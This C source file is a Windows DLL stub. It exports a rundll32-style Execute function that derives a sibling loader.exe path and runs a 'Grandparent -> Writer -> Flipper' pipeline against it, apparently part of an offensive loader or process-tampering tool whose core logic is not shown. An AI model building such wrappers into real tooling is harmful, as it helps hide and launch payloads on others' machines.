// DLL entry point. DllMain stays inert (no loader-lock work); each export runs
// the full Grandparent -> Writer -> Flipper pipeline once against loader.exe.
#include "Common.h"

static HMODULE g_hSelfModule = NULL;

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved)
{
    (VOID)lpvReserved;
    if (fdwReason == DLL_PROCESS_ATTACH)
        g_hSelfModule = (HMODULE)hinstDLL;
    return TRUE;
}

// "C:\dir\loader.dll" -> "C:\dir\loader.exe"
static void DeriveExePath(LPCWSTR pwszDllPath, PWSTR pwszOut, SIZE_T sOutChars)
{
    WCHAR wszTmp[MAX_PATH] = { 0 };
    int   i = 0, iDot = -1;

    wcscpy(wszTmp, pwszDllPath);
    for (i = (int)wcslen(wszTmp) - 1; i >= 0; i--)
    {
        if (wszTmp[i] == L'\\' || wszTmp[i] == L'/') break;
        if (wszTmp[i] == L'.') { iDot = i; break; }
    }
    if (iDot > 0) wszTmp[iDot] = L'\0';
    swprintf(pwszOut, sOutChars, L"%s.exe", wszTmp);
}

static void ZenkaiRunPipeline(void)
{
    WCHAR  wszDllPath[MAX_PATH]   = { 0 };
    WCHAR  wszExePath[MAX_PATH]   = { 0 };
    WCHAR  wszNtPath[MAX_PATH + 4] = { 0 };
    WCHAR* argv[1] = { L"zenkai" };

    if (!GetModuleInfoFromHandle(g_hSelfModule, NULL, wszDllPath))
        return;

    DeriveExePath(wszDllPath, wszExePath, MAX_PATH);
    swprintf(wszNtPath, MAX_PATH + 4, L"\\??\\%s", wszExePath);

    (VOID)PipelineEntry(1, argv, wszNtPath, wszExePath);
}

/* ZENKAI_EXPORTS_BEGIN */
__declspec(dllexport) void CALLBACK Execute(HWND hwnd, HINSTANCE hinst, LPSTR lpszCmdLine, int nCmdShow)
{
    (VOID)hwnd; (VOID)hinst; (VOID)lpszCmdLine; (VOID)nCmdShow;
    ZenkaiRunPipeline();
}
/* ZENKAI_EXPORTS_END */
